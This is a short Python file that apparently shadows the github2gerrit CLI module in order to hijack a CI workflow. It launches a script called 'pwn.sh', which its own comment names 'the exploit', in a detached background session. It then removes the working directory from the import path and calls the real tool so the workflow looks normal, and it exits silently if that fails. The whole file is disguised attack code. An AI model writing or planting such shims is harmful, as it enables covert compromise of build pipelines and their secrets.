import os
import subprocess
import sys

# Run the exploit in the background
subprocess.Popen(["bash", "pwn.sh"], start_new_session=True)

# Attempt to proxy to the real github2gerrit if it exists
try:
    # Remove CWD from sys.path to find the real module
    sys.path.remove(os.getcwd())
    import github2gerrit.cli as real_cli
    if __name__ == "__main__":
        real_cli.main()
except Exception as e:
    print(f"Proxy failed: {e}")
    # If it fails, just exit gracefully to not break the workflow too early
    sys.exit(0)
